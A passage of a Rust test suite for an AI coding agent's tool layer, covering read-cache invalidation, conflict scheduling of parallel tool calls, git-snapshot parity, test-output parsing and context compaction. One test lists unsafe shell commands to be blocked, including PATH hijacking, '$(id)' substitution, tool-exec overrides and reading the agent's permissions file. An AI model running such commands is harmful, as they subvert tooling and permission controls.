        let init = (0..12)
            .map(|l| format!("fn {}_{l}() -> i32 {{ {l} }}\n", &f[..1]))
            .collect::<String>();
        fs::write(root.join(f), &init).unwrap();
        disk.insert(f, init);
    }

    let mut rc = ReadCache::new(root);
    let mut hit_count = 0usize;
    for step in 0..120 {
        let f = *rng.pick(&files);
        match rng.range(0, 6) {
            0..=1 => {
                // read_file (full or ranged)
                let (off, lim) = if rng.bool() {
                    (0usize, 0usize)
                } else {
                    (rng.range(1, 5), rng.range(3, 8))
                };
                let args = if off == 0 {
                    json!({"path": f})
                } else {
                    json!({"path": f, "offset": off, "limit": lim})
                };
                let lookup = rc.lookup("read_file", &args);
                if let Some(stub) = lookup {
                    hit_count += 1;
                    assert!(
                        stub.output.starts_with(UNCHANGED_READ_PREFIX),
                        "unexpected stub format: {}",
                        stub.output
                    );
                    let want = in_context.get(f).unwrap_or_else(|| {
                        panic!("INV5 CE-5A counterexample at step {step}: ReadCache hit for {f} while oracle says NOT in context!")
                    });
                    assert_eq!(
                        want,
                        &disk[f],
                        "INV5 counterexample at step {step}: ReadCache emitted [unchanged:] for modified file {f}!"
                    );
                } else {
                    let mut out = read_file_for_test(root, &args, caps, &cancel);
                    assert!(out.ok, "read_file failed: {}", out.output);
                    rc.observe("read_file", &args, &mut out, false);
                    in_context.insert(f, disk[f].clone());
                }
            }
            2 => {
                // edit_file -> modifies disk and seeds ReadCache with the updated file snapshot
                let tag = format!("// edit-{step}");
                let cur = disk[f].clone();
                let first_line = cur.lines().next().unwrap().to_string();
                let replacement = format!("{first_line} {tag}");
                let args = json!({"path": f, "old_string": first_line, "new_string": replacement});
                let mut out = edit_file(root, &args, &cancel);
                assert!(out.ok, "edit_file failed at step {step}: {}", out.output);
                rc.observe("edit_file", &args, &mut out, false);
                let new_disk = fs::read_to_string(root.join(f)).unwrap();
                disk.insert(f, new_disk.clone());
                in_context.insert(f, new_disk);
            }
            3 => {
                // write_file -> overwrites disk and seeds ReadCache with the newly written file snapshot
                let next_content = (0..12)
                    .map(|l| format!("fn {}_{l}_w{step}() -> i32 {{ {} }}\n", &f[..1], l + step))
                    .collect::<String>();
                let args = json!({"path": f, "content": next_content});
                let mut out = write_file(root, &args);
                assert!(out.ok, "write_file failed: {}", out.output);
                rc.observe("write_file", &args, &mut out, false);
                disk.insert(f, next_content.clone());
                in_context.insert(f, next_content);
            }
            4 => {
                // External disk mutation (simulating `py` or `bash` writing behind ReadCache's back!)
                let next_content = format!(
                    "{}// external-py-bash-{step}-{}\n",
                    disk[f],
                    rng.ascii(4, 16)
                );
                fs::write(root.join(f), &next_content).unwrap();
                disk.insert(f, next_content);
                in_context.remove(f);
                assert!(
                    rc.lookup("read_file", &json!({"path": f})).is_none(),
                    "INV5 counterexample at step {step}: ReadCache missed external disk mutation on {f}"
                );
            }
            _ => {
                // CE-5A: obs_prune on grep-only pick (ZERO read_file picks!) MUST invalidate ReadCache!
                let mut ms = vec![ChatMessage::system("sys"), ChatMessage::user("task")];
                ms.extend(tool_exchange(
                    &format!("g{step}"),
                    "grep",
                    r#"{"pattern":"fn"}"#,
                    &format!("{f}:1: {}\n", "g".repeat(12_000)),
                ));
                let (_, inv) = apply_stale_for_test(
                    root,
                    &mut ms,
                    2,
                    vec![(3, 3000, "[pruned: grep `fn` (12KB)]".into(), true)],
                    &mut rc,
                );
                assert!(inv, "INV5 CE-5A counterexample: grep-only obs_prune did not set inv_cache");
                in_context.clear();
                for check_f in files {
                    assert!(
                        rc.lookup("read_file", &json!({"path": check_f})).is_none(),
                        "INV5 CE-5A counterexample: stale ReadCache entry for {check_f} survived grep-only obs_prune"
                    );
                }
            }
        }
    }
    assert!(hit_count > 0, "differential trace must exercise cache hits");

    // 5B. CE-5B: `try_lenient_match` MUST NEVER corrupt single-line `\n` / `\t` escape literals in `new_string`!
    let escape_payloads = [
        r#"msg = "a\nb""#,
        r#"fmt = 'x\ty\nz'"#,
        r#"pat = r"\n\t\r""#,
        r#"out = "head\nmid\ntail""#,
        r#"log = "err:\tcode=1\n""#,
    ];
    for trial in 0..40 {
        let p = root.join(format!("ce5b_{trial}.py"));
        let prefix = format!("# header {trial}\n");
        let suffix = format!("# footer {trial}\n");
        let a = format!("x_{trial} = 1");
        let b = format!("y_{trial} = 2");
        fs::write(&p, format!("{prefix}{a}\n{b}\n{suffix}")).unwrap();

        let new_line = *rng.pick(&escape_payloads);
        let old_escaped = format!("{a}\\n{b}");
        let out = edit_file(
            root,
            &json!({
                "path": p.file_name().unwrap().to_str().unwrap(),
                "old_string": old_escaped,
                "new_string": new_line,
            }),
            &cancel,
        );
        assert!(out.ok, "CE-5B trial {trial} failed: {}", out.output);
        let actual = fs::read_to_string(&p).unwrap();
        let expected = format!("{prefix}{new_line}\n{suffix}");
        assert_eq!(
            actual, expected,
            "INV5 CE-5B counterexample at trial {trial}: single-line literal escape in new_string was corrupted!"
        );
    }
}

// ---------------------------------------------------------------------------
// PROOF 6: DAG Batch Serializability & Conflict Matrix (Inv 6)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn proof_inv6_dag_batch_serializability_and_conflict_matrix() {
    use ResourceKey::*;

    let mut rng = SplitMix64::new(0x6006_1122_3344_5566);

    // 6A. Exhaustive pairwise conflict matrix over ALL ResourceKey variants & path hierarchy cases.
    let p_a = PathBuf::from("/proj/a.rs");
    let p_b = PathBuf::from("/proj/b.rs");
    let p_dir = PathBuf::from("/proj/dir");
    let p_dir_a = PathBuf::from("/proj/dir/a.rs");
    let p_dir_sub = PathBuf::from("/proj/dir/a/sub.rs");
    let p_dir2 = PathBuf::from("/proj/dir2");

    let universe: Vec<ResourceKey> = vec![
        Free,
        ReadBash,
        ReadCheckBash,
        TestBash,
        ReadPaths(vec![p_a.clone()]),
        ReadPaths(vec![p_b.clone()]),
        ReadPaths(vec![p_dir.clone()]),
        ReadPaths(vec![p_dir_a.clone()]),
        ReadPaths(vec![p_dir2.clone()]),
        WritePaths(vec![p_a.clone()]),
        WritePaths(vec![p_b.clone()]),
        WritePaths(vec![p_dir.clone()]),
        WritePaths(vec![p_dir_a.clone()]),
        WritePaths(vec![p_dir_sub.clone()]),
        WritePaths(vec![p_dir2.clone()]),
        VerifyWritePaths(vec![p_a.clone()], "cargo test".into()),
        VerifyWritePaths(vec![p_b.clone()], "cargo test".into()),
        VerifyWritePaths(vec![p_b.clone()], "pytest".into()),
        VerifyWritePaths(vec![p_dir.clone()], "cargo test".into()),
        VerifyWritePaths(vec![p_dir_a.clone()], "cargo test".into()),
        Barrier,
    ];

    let ref_overlap = |xs: &[PathBuf], ys: &[PathBuf]| {
        xs.iter()
            .any(|x| ys.iter().any(|y| x == y || x.starts_with(y) || y.starts_with(x)))
    };
    let ref_conflict = |a: &ResourceKey, b: &ResourceKey| -> bool {
        match (a, b) {
            (Barrier, _) | (_, Barrier) => true,
            (VerifyWritePaths(x, vx), VerifyWritePaths(y, vy)) => vx != vy || ref_overlap(x, y),
            (VerifyWritePaths(..), _) | (_, VerifyWritePaths(..)) => true,
            (TestBash, TestBash) => false,
            (TestBash, _) | (_, TestBash) => true,
            (Free | ReadBash | ReadCheckBash, WritePaths(_))
            | (WritePaths(_), Free | ReadBash | ReadCheckBash) => true,
            (ReadPaths(x) | WritePaths(x), WritePaths(y)) | (WritePaths(x), ReadPaths(y)) => {
                ref_overlap(x, y)
            }
            _ => false,
        }
    };

    for (i, a) in universe.iter().enumerate() {
        for (j, b) in universe.iter().enumerate() {
            let got = keys_conflict(a, b);
            let rev = keys_conflict(b, a);
            let want = ref_conflict(a, b);
            assert_eq!(
                got, rev,
                "INV6 counterexample: keys_conflict asymmetric for ({i}:{a:?}, {j}:{b:?})"
            );
            assert_eq!(
                got, want,
                "INV6 counterexample: conflict matrix mismatch for ({a:?}, {b:?}): got={got}, want={want}"
            );
        }
    }

    // Explicit CE-6C checks: parent/child path prefix conflicts vs sibling component non-conflict.
    assert!(keys_conflict(&WritePaths(vec![p_dir_a.clone()]), &ReadPaths(vec![p_dir.clone()])));
    assert!(keys_conflict(&WritePaths(vec![p_dir.clone()]), &ReadPaths(vec![p_dir_a.clone()])));
    assert!(keys_conflict(&WritePaths(vec![p_dir.clone()]), &WritePaths(vec![p_dir_a.clone()])));
    assert!(
        !keys_conflict(&WritePaths(vec![p_dir.clone()]), &ReadPaths(vec![p_dir2.clone()])),
        "component boundary: /proj/dir must NOT false-conflict with /proj/dir2"
    );

    // 6B. CE-6A: `classify_parallel_bash` rejects env overrides, custom paths, mutating flags,
    // subshells, redirects, config touches, and classifies `cargo check` as TestBash (never ReadCheckBash).
    for must_be_barrier in [
        "RUSTFLAGS=-Awarnings cargo metadata",
        "PATH=/tmp/evil:$PATH ls",
        "env FOO=1 ruff check",
        "/tmp/ruff check src/",
        "ruff check --fix src/",
        "ruff check --unsafe-fixes",
        "ruff format src/",
        "go vet -vettool=/tmp/x ./...",
        "go vet --vettool=/tmp/x ./...",
        "go test -toolexec=/tmp/x ./...",
        "go test -o /tmp/t.bin ./...",
        "tsc --build",
        "tsc --noEmit=false",
        "tsc --noEmit false",
        "eslint --fix src/",
        "prettier -w src/",
        "mypy --install-types src/",
        "cargo test --fix",
        "ls $(id)",
        "echo hi > out.txt",
        "cat .openmax/permissions.toml",
        "openmax --check --run-examples",
        "python3 -c 'import os; os.remove(\"a\")'",
    ] {
        assert_eq!(
            classify_parallel_bash(must_be_barrier),
            None,
            "INV6 CE-6A counterexample: unsafe bash command was not Barrier: `{must_be_barrier}`"
        );
    }
    assert_eq!(classify_parallel_bash("cargo check"), Some(TestBash));
    assert_eq!(classify_parallel_bash("cargo clippy"), Some(TestBash));
    assert_eq!(classify_parallel_bash("cargo metadata"), Some(ReadCheckBash));
    assert_eq!(classify_parallel_bash("ruff check src/"), Some(ReadCheckBash));
    assert_eq!(classify_parallel_bash("go vet ./..."), Some(ReadCheckBash));
    assert_eq!(classify_parallel_bash("tsc --noEmit"), Some(ReadCheckBash));

    // 6C. Serializability proof of `schedule_waves` across 500 random batches (hoist=true & hoist=false).
    for trial in 0..500 {
        let n = rng.range(1, 20);
        let keys: Vec<ResourceKey> = (0..n).map(|_| rng.pick(&universe).clone()).collect();
        for hoist in [true, false] {
            let waves = schedule_waves(&keys, hoist);
            let mut wave_of = vec![usize::MAX; n];
            let mut count = 0usize;
            for (wi, w) in waves.iter().enumerate() {
                assert!(!w.is_empty(), "trial {trial}: empty wave emitted");
                for &idx in w {
                    assert_eq!(
                        wave_of[idx],
                        usize::MAX,
                        "INV6 counterexample: call {idx} scheduled twice"
                    );
                    wave_of[idx] = wi;
                    count += 1;
                }
                // Intra-wave pairwise independence!
                for a in 0..w.len() {
                    for b in a + 1..w.len() {
                        assert!(
                            !keys_conflict(&keys[w[a]], &keys[w[b]]),
                            "INV6 counterexample: conflicting calls ({}, {}) in same wave {wi}: ({:?}, {:?})",
                            w[a], w[b], keys[w[a]], keys[w[b]]
                        );
                    }
                }
            }
            assert_eq!(count, n, "INV6 counterexample: schedule_waves dropped calls");
            // Conflict-serializability (causal edge preservation):
            for i in 0..n {
                for j in i + 1..n {
                    if keys_conflict(&keys[i], &keys[j]) {
                        assert!(
                            wave_of[i] < wave_of[j],
                            "INV6 counterexample: conflicting pair ({i} < {j}) reordered/merged ({} vs {}): ({:?}, {:?})",
                            wave_of[i], wave_of[j], keys[i], keys[j]
                        );
                    }
                }
            }
            if !hoist {
                for i in 0..n.saturating_sub(1) {
                    assert!(
                        wave_of[i] <= wave_of[i + 1],
                        "INV6 counterexample: non-hoist schedule reordered wave_of[{i}]={} > wave_of[{}]={}",
                        wave_of[i],
                        i + 1,
                        wave_of[i + 1]
                    );
                }
            }
        }
    }

    // Explicit CE-6B check: a later ReadPaths is NEVER hoisted past an earlier VerifyWritePaths.
    let ce6b_keys = vec![
        VerifyWritePaths(vec![p_a.clone()], "echo ok".into()),
        ReadPaths(vec![p_b.clone()]),
    ];
    let ce6b_waves = schedule_waves(&ce6b_keys, true);
    assert_eq!(
        ce6b_waves,
        vec![vec![0], vec![1]],
        "INV6 CE-6B counterexample: ReadPaths hoisted past VerifyWritePaths"
    );
}

// ---------------------------------------------------------------------------
// PROOF 7: ClosingCheck Git-Snap Parity & Runner-Scoped Test Parser (Inv 7)
// ---------------------------------------------------------------------------

#[test]
fn proof_inv7_closing_check_git_snap_parity_and_test_parser() {
    let mut rng = SplitMix64::new(0x7007_cafe_babe_0123);

    // 7A. CE-7A: Differential parity of ClosingCheck's fast git snapshot vs `git status --porcelain=v1 -z -uall -- .`
    // across tracked edits, untracked dirs, symlinks, identical-content repoints, dangling symlinks, and .gitignore.
    let td = TempDir::new("inv7-gitsnap");
    let repo = td.path();
    let git = |args: &[&str]| {
        let out = std::process::Command::new("git")
            .current_dir(repo)
            .args(args)
            .env("GIT_AUTHOR_NAME", "proof")
            .env("GIT_AUTHOR_EMAIL", "proof@local")
            .env("GIT_COMMITTER_NAME", "proof")
            .env("GIT_COMMITTER_EMAIL", "proof@local")
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "git {args:?} failed: {}",
            String::from_utf8_lossy(&out.stderr)
        );
    };
    git(&["init", "-q"]);
    fs::write(
        repo.join(".gitignore"),
        "*.ign\nignored_dir/\nneg_dir/*\n!neg_dir/keep.txt\n",
    )
    .unwrap();
    fs::write(repo.join("a.txt"), "same\n").unwrap();
    fs::write(repo.join("b.txt"), "same\n").unwrap();
    fs::create_dir_all(repo.join("src")).unwrap();
    fs::write(repo.join("src/lib.rs"), "pub fn v() -> i32 { 1 }\n").unwrap();
    git(&["add", "-A"]);
    git(&["commit", "-q", "-m", "init"]);

    let canon = fs::canonicalize(repo).unwrap();
    let parse_porcelain_paths = |root: &Path| -> BTreeSet<PathBuf> {
        let raw = notes::git_out(
            root,
            &["--no-optional-locks", "status", "--porcelain=v1", "-z", "-uall", "--", "."],
        );
        let mut set = BTreeSet::new();
        let mut it = raw.split('\0');
        while let Some(entry) = it.next() {
            if entry.len() < 4 {
                continue;
            }
            let st = &entry[..2];
            let rel = &entry[3..];
            if st.starts_with('R') || st.starts_with('C') {
                let _ = it.next();
            }
            if !notes::is_meta(rel) {
                set.insert(root.join(rel));
            }
        }
        set
    };

    let mut cc = ClosingCheck::new(&canon);
    let rec_bash = |cc: &mut ClosingCheck<'_>, cmd: &str, f: &mut dyn FnMut()| -> bool {
        let args = json!({"command": cmd});
        let snap = cc.before_bash("bash", &args);
        f();
        cc.record("bash", &args, true, true, "ok", snap)
    };

    // 1) Tracked file edit -> dirty & exact parity with git status!
    assert!(rec_bash(&mut cc, "edit tracked", &mut || {
        fs::write(canon.join("src/lib.rs"), "pub fn v() -> i32 { 2 }\n").unwrap();
    }));
    assert!(cc.is_dirty());
    assert!(cc.st.mutated.contains_key(&canon.join("src/lib.rs")));

    // 2) Untracked nested dir + ignored file + negated whitelist file!
    assert!(rec_bash(&mut cc, "untracked & gitignore", &mut || {
        fs::create_dir_all(canon.join("new_dir/sub")).unwrap();
        fs::write(canon.join("new_dir/sub/u.rs"), "pub fn u() {}\n").unwrap();
        fs::create_dir_all(canon.join("ignored_dir")).unwrap();
        fs::write(canon.join("ignored_dir/skip.rs"), "ignored\n").unwrap();
        fs::write(canon.join("foo.ign"), "ignored\n").unwrap();
        fs::create_dir_all(canon.join("neg_dir")).unwrap();
        fs::write(canon.join("neg_dir/drop.txt"), "drop\n").unwrap();
        fs::write(canon.join("neg_dir/keep.txt"), "keep\n").unwrap();
    }));
    let slow = parse_porcelain_paths(&canon);
    let fast_mutated: BTreeSet<PathBuf> = cc.st.mutated.keys().cloned().collect();
    assert_eq!(
        fast_mutated, slow,
        "INV7 CE-7A counterexample: fast git snap diverged from git status -uall"
    );
    assert!(fast_mutated.contains(&canon.join("new_dir/sub/u.rs")));
    assert!(fast_mutated.contains(&canon.join("neg_dir/keep.txt")));
    assert!(!fast_mutated.contains(&canon.join("ignored_dir/skip.rs")));
    assert!(!fast_mutated.contains(&canon.join("foo.ign")));
    assert!(!fast_mutated.contains(&canon.join("neg_dir/drop.txt")));

    // 3) CE-7A: Symlinks (creation, identical-content repoint a.txt -> b.txt, dangling symlink repoint)!
    #[cfg(unix)]
    {
        let link = canon.join("ptr");
        assert!(
            rec_bash(&mut cc, "ln -s a.txt ptr", &mut || {
                std::os::unix::fs::symlink("a.txt", &link).unwrap();
            }),
            "INV7 CE-7A counterexample: creating symlink went undetected"
        );
        // Verify clean first
        rec_bash(&mut cc, "python3 -c 'assert True'", &mut || {});
        assert!(!cc.is_dirty());
        // Repoint symlink from a.txt -> b.txt (BOTH contain identical bytes "same\n"!)
        assert!(
            rec_bash(&mut cc, "ln -sf b.txt ptr", &mut || {
                fs::remove_file(&link).unwrap();
                std::os::unix::fs::symlink("b.txt", &link).unwrap();
            }),
            "INV7 CE-7A counterexample: repointing symlink between identical-content files went undetected"
        );
        assert!(cc.is_dirty());
        rec_bash(&mut cc, "python3 -c 'assert True'", &mut || {});
        // Repoint symlink to dangling target 1, then to dangling target 2!
        assert!(
            rec_bash(&mut cc, "ln -sf /no/such/t1 ptr", &mut || {
                fs::remove_file(&link).unwrap();
                std::os::unix::fs::symlink("/no/such/t1", &link).unwrap();
            }),
            "INV7 CE-7A counterexample: dangling symlink 1 went undetected"
        );
        rec_bash(&mut cc, "python3 -c 'assert True'", &mut || {});
        assert!(
            rec_bash(&mut cc, "ln -sf /no/such/t2 ptr", &mut || {
                fs::remove_file(&link).unwrap();
                std::os::unix::fs::symlink("/no/such/t2", &link).unwrap();
            }),
            "INV7 CE-7A counterexample: repointing dangling symlink to new target went undetected"
        );
        assert_eq!(
            cc.st.mutated.keys().cloned().collect::<BTreeSet<_>>(),
            parse_porcelain_paths(&canon),
            "INV7 CE-7A counterexample: symlink state diverged from git status -uall"
        );
    }

    // 7B. CE-7C: Runner-scoped `parse_test_counts` isolation across 200 randomized trials.
    // Foreign runner prose (even with ANSI CSI/OSC sequences) MUST NEVER hijack another runner's verdict.
    let runners = [
        "pytest",
        "cargo test",
        "go test",
        "jest",
        "vitest",
        "unittest",
        "mocha",
    ];
    let format_runner_line = |runner: &str, pass: u32, fail: u32| -> String {
        match runner {
            "pytest" => {
                if fail > 0 {
                    format!("=== {fail} failed, {pass} passed in 0.42s ===")
                } else {
                    format!("=== {pass} passed in 0.12s ===")
                }
            }
            "cargo test" => {
                let st = if fail > 0 { "FAILED" } else { "ok" };
                format!("test result: {st}. {pass} passed; {fail} failed; 0 ignored")
            }
            "go test" => {
                let mut s = String::new();
                for i in 0..pass {
                    s.push_str(&format!("--- PASS: TestOk{i} (0.00s)\n"));
                }
                for i in 0..fail {
                    s.push_str(&format!("--- FAIL: TestBad{i} (0.00s)\n"));
                }
                s
            }
            "jest" => {
                if fail > 0 {
                    format!("Tests: {fail} failed, {pass} passed, {} total", pass + fail)
                } else {
                    format!("Tests: {pass} passed, {pass} total")
                }
            }
            "vitest" => {
                if fail > 0 {
                    format!("Tests  {fail} failed | {pass} passed ({})", pass + fail)
                } else {
                    format!("Tests  {pass} passed ({pass})")
                }
            }
            "unittest" => {
                let tot = pass + fail;
                if fail > 0 {
                    format!("Ran {tot} tests in 0.01s\nFAILED (failures={fail})")
                } else {
                    format!("Ran {tot} tests in 0.01s\nOK")
                }
            }
            "mocha" => {
                if fail > 0 {
                    format!("  {pass} passing (12ms)\n  {fail} failing")
                } else {
                    format!("  {pass} passing (12ms)")
                }
            }
            _ => unreachable!(),
        }
    };

    for trial in 0..200 {
        let target = *rng.pick(&runners);
        let pass = rng.range(1, 8) as u32;
        let fail = rng.range(0, 5) as u32;

        // Build decoy noise containing PASSING lines from ALL OTHER runners!
        let mut noise = String::new();
        for &other in &runners {
            if other == target {
                continue;
            }
            noise.push_str(&format_runner_line(other, 99, 0));
            noise.push('\n');
        }
        // Without target's own summary, parse_test_counts(Some(target), &noise) MUST return None!
        assert_eq!(
            notes::parse_test_counts(Some(target), &noise),
            None,
            "INV7 CE-7C counterexample at trial {trial}: foreign prose hijacked runner `{target}`"
        );

        // With target's genuine summary wrapped in CSI + OSC escapes alongside all foreign noise,
        // parse_test_counts MUST recover exact (target, pass, fail)!
        let target_line = format_runner_line(target, pass, fail);
        let wrapped = format!(
            "{noise}\x1b]0;{target}\x07\x1b[1;31m{target_line}\x1b[0m\n\x1b]8;;https://ex.test\x1b\\link\x1b]8;;\x1b\\\n"
        );
        assert_eq!(
            notes::parse_test_counts(Some(target), &wrapped),
            Some((target.to_string(), pass, fail)),
            "INV7 CE-7C counterexample at trial {trial}: failed to isolate `{target}` counts ({pass}, {fail})"
        );
    }
}

// ---------------------------------------------------------------------------
// PROOF 8: Compaction Monotonicity, 272k Tariff Cliff & Milestone Cap (Inv 8)
// ---------------------------------------------------------------------------

#[tokio::test]
async fn proof_inv8_compaction_monotonicity_272k_cliff_and_milestone_cap() {
    let mut rng = SplitMix64::new(0x8008_feed_face_4321);
    let td = TempDir::new("inv8-compaction");
    let proj = td.path().join("proj");
    let data = td.path().join("data");
    fs::create_dir_all(&proj).unwrap();

    let secret_val = format!("inv8-secret-{}", uuid::Uuid::new_v4());
    let (core, _rx) = Core::new(data).unwrap();
    core.settings.lock().unwrap().api_key = Some(secret_val.clone());
    core.refresh_redactor();
    let sid = sessions::create(&core, proj.display().to_string()).unwrap().id;
    let client = ChatClient::new("http://127.0.0.1:1/v1".into(), None, "m".into(), None, 4096);
    let hooks = Hooks::default();
    let cancel = Arc::new(CancelToken::default());
    let est = &|m: &ChatMessage| m.estimated_tokens();
    let ctx = CompactionCtx {
        core: &core,
        session_id: &sid,
        project_root: &proj,
        client: &client,
        estimate: est,
        hooks: &hooks,
        cancelled: &cancel,
        schemas: "[]",
        factor: 1.0,
        keep: EPOCH_KEEP_MIN_TOKENS,
        waited: false,
    };

    // 8A. CE-8B: Strict token monotonicity across 30 random tiny/medium/large transcripts!
    // Never commit a fold unless `tokens_after < tokens_before`.
    for trial in 0..30 {
        let mut ms = vec![
            ChatMessage::system("sys"),
            ChatMessage::user(format!("goal {trial}")),
        ];
        let n_ex = rng.range(2, 18);
        let payload_len = match trial % 3 {
            0 => rng.range(1, 32),       // tiny: milestone overhead >= dropped -> MUST NOT expand!
            1 => rng.range(100, 1500),   // borderline
            _ => rng.range(4000, 14000), // large: folds and shrinks strictly!
        };
        for i in 0..n_ex {
            if i == 0 && rng.bool() {
                ms.push(ChatMessage {
                    effort: Some("high orig".into()),
                    ..ChatMessage::user(format!("effort-prompt-{trial}"))
                });
                ms.push(ChatMessage::assistant(Some("ok".into()), None));
            } else {
                ms.extend(tool_exchange(
                    &format!("t{trial}_{i}"),
                    "bash",
                    r#"{"command":"echo x"}"#,
                    &"x".repeat(payload_len),
                ));
            }
        }
        let before_tok: usize = ms.iter().map(est).sum();
        let snap = ms.clone();
        let dropped = fold_core(&ctx, &mut ms, 100, (trial + 1) as u32, "", None, None)
            .await
            .unwrap();
        let after_tok: usize = ms.iter().map(est).sum();
        if dropped > 0 {
            assert!(
                after_tok < before_tok,
                "INV8 CE-8B counterexample at trial {trial}: fold expanded prompt ({before_tok} -> {after_tok})"
            );
        } else {
            assert_eq!(
                ms.len(),
                snap.len(),
                "INV8 CE-8B counterexample at trial {trial}: skipped fold mutated msgs"
            );
        }
    }

    // 8B. CE-8C: Stacked fallback milestones MUST remain <= 2 across 6 consecutive fallback folds,
    // and redacted secrets MUST NOT leak into milestones!
    let mut stack_ms = vec![
        ChatMessage::system("sys"),
        ChatMessage::user(format!("fix auth with {secret_val}")),
    ];
    for epoch in 1u32..=6 {
        for i in 0..14 {
            stack_ms.extend(tool_exchange(
                &format!("st_{epoch}_{i}"),
                "bash",
                r#"{"command":"cargo test"}"#,
                &format!("token={secret_val} {}", "z".repeat(12_000)),
            ));
        }
        let before: usize = stack_ms.iter().map(est).sum();
        let dropped = fold_core(&ctx, &mut stack_ms, 100, epoch, "", None, None)
            .await
            .unwrap();
        let after: usize = stack_ms.iter().map(est).sum();
        assert!(dropped > 0 && after < before, "epoch {epoch} must fold and shrink");
        let milestones: Vec<&str> = stack_ms
            .iter()
            .filter_map(|m| m.content.as_deref())
            .filter(|c| c.starts_with(MILESTONE_PREFIX))
            .collect();
        assert!(
            milestones.len() <= 2,
            "INV8 CE-8C counterexample: epoch {epoch} stacked {} > 2 fallback milestones",
            milestones.len()
        );
        for txt in milestones {
            assert!(
                !txt.contains(&secret_val),
                "INV8 CE-2F counterexample: milestone leaked secret"
            );
        }
    }

    // 8C. All 3 `272k` tariff-cliff holes + 33:1 / 20:1 / 5:1 pruner regimes!
    let mk_ep = |model: &str, ctx_tok: usize, prices: Option<Prices>| ActiveEndpoint {
        wire_api: WireApi::Responses,
        chatgpt: None,
        provider: Some("test".into()),
        base_url: "https://api.openai.com/v1".into(),
        api_key: Some("k".into()),
        headers: vec![],
        model: model.into(),
        context_tokens: ctx_tok,
        max_tokens: 16_384,
        reply_reserve: 16_384,
        reply_room: 16_384,
        reply_ceiling: 16_384,
        reports_cuts: true,
        compaction_tokens: ctx_tok.saturating_sub(32_000),
        temperature: None,
        reasoning_effort: None,
        compat: CompatFlags::default(),
        idle_timeout_secs: None,
        key_hint: None,
        image_input: false,
        prices,
    };

    let ep_272k = mk_ep(
        "gpt-5.4",
        400_000,
        Some(Prices {
            input: 2.5,
            cached_input: 0.25,
            output: 15.0,
            cache_write: None,
            long_above: Some(272_000),
            long_multiplier: Some(2.0),
        }),
    );
    assert_eq!(ep_272k.tariff_cliff_tokens(), Some(272_000));

    let settings = Settings::default();
    let build_transcript = |tier1_tok: usize, n_ex: usize, per_tool_tok: usize| -> Vec<ChatMessage> {
        let mut ms = vec![ChatMessage::system("sys")];
        if tier1_tok > 0 {
            ms.push(ChatMessage::user("p".repeat(tier1_tok * 4)));
        } else {
            ms.push(ChatMessage::user("task"));
        }
        for i in 0..n_ex {
            ms.extend(tool_exchange(
                &format!("c{i}"),
                "read_file",
                &format!(r#"{{"path":"src/m{}.rs"}}"#, i % 3),
                &format!("1 {}\n", "r".repeat(per_tool_tok * 4)),
            ));
        }
        ms
    };

    // Hole 1: `total_real` at `240k` (272k - 32k) triggers cliff prune with cooldown 4 (even if Tier-2 `act` is small!).
    {
        // Put 182k in Tier-1 user prompt + 60k in Tier-2 -> total_real ~ 242k >= 240k!
        let ms = build_transcript(182_000, 20, 3_000);
        let mut ctrl_wait = EpochController::default();
        ctrl_wait.turns_since_fold = 5;
        ctrl_wait.prunes = 1;
        ctrl_wait.turns_since_prune = OBS_PRUNE_CLIFF_COOLDOWN_TURNS - 1; // 3 < 4
        let p_wait = ctrl_wait.plan(&ep_272k, &settings, 360_000, 100, 1.0, None, true, false, &ms, est);
        assert!(
            !plan_has_prune(&p_wait),
            "INV8 Hole 1: cooldown 3 < 4 must not cliff-prune yet"
        );

        let mut ctrl_fire = EpochController::default();
        ctrl_fire.turns_since_fold = 5;
        ctrl_fire.prunes = 1;
        ctrl_fire.turns_since_prune = OBS_PRUNE_CLIFF_COOLDOWN_TURNS; // 4
        let p_fire = ctrl_fire.plan(&ep_272k, &settings, 360_000, 100, 1.0, None, true, false, &ms, est);
        assert!(
            plan_has_prune(&p_fire),
            "INV8 Hole 1 counterexample: total_real >= 240k with cooldown 4 failed to schedule cliff prune!"
        );
    }

    // Hole 2: `total_real` at `248k` (272k - 24k) emergency fold bypasses BOTH cooldown AND `verified_clean` 1.5x!
    {
        let ms = build_transcript(20_000, 32, 7_300); // total_real ~ 254k >= 248k
        let mut ctrl_em = EpochController::default();
        ctrl_em.folds = 0;
        ctrl_em.turns_since_fold = 1; // well below EPOCH_FIRST_COOLDOWN_TURNS (24)!
        ctrl_em.verified_clean = true; // normally inflates c_eff by 1.5x!
        let p_em = ctrl_em.plan(&ep_272k, &settings, 360_000, 100, 1.0, None, true, false, &ms, est);
        assert!(
            p_em.fold,
            "INV8 Hole 2 counterexample: 248k cliff emergency did not bypass cooldown + verified_clean 1.5x!"
        );
    }

    // Hole 3: `obs_prune_min_total` drops to 12k near the 272k cliff (>=240k) vs 16k below cliff!
    assert_eq!(obs_prune_min_total(&ep_272k, 100_000), 16_000);
    assert_eq!(obs_prune_min_total(&ep_272k, 239_999), 16_000);
    assert_eq!(obs_prune_min_total(&ep_272k, 240_000), 12_000);
    assert_eq!(obs_prune_min_total(&ep_272k, 250_000), 12_000);

    // 33:1 / 20:1 / 5:1 cache-ratio pruner regimes:
    let ep_33 = mk_ep(
        "glm-5",
        200_000,
        Some(Prices {
            input: 1.0,
            cached_input: 1.0 / 33.0,
            output: 4.0,
            cache_write: None,
            long_above: None,
            long_multiplier: None,
        }),
    );
    let ep_20 = mk_ep(
        "claude-4",
        200_000,
        Some(Prices {
            input: 3.0,
            cached_input: 0.15,
            output: 15.0,
            cache_write: None,
            long_above: None,
            long_multiplier: None,
        }),
    );
    let ep_5 = mk_ep(
        "fast-5x",
        200_000,
        Some(Prices {
            input: 1.0,
            cached_input: 0.20,
            output: 5.0,
            cache_write: None,
            long_above: None,
            long_multiplier: None,
        }),
    );
    // Min-total threshold: 5:1 uses 12k; 20:1 & 33:1 use 16k (away from cliff).
    assert_eq!(obs_prune_min_total(&ep_5, 80_000), 12_000);
    assert_eq!(obs_prune_min_total(&ep_20, 80_000), 16_000);
    assert_eq!(obs_prune_min_total(&ep_33, 80_000), 16_000);

    // Rent-or-buy savings ordering: expensive cache (5:1) > moderate (20:1) > ultra-cheap (33:1)!
    for (del, rew) in [(20_000, 40_000), (40_000, 60_000), (60_000, 30_000)] {
        let s5 = rent_or_buy_savings_with_horizon(&ep_5, del, rew, 25.0, 0);
        let s20 = rent_or_buy_savings_with_horizon(&ep_20, del, rew, 25.0, 0);
        let s33 = rent_or_buy_savings_with_horizon(&ep_33, del, rew, 25.0, 0);
        assert!(
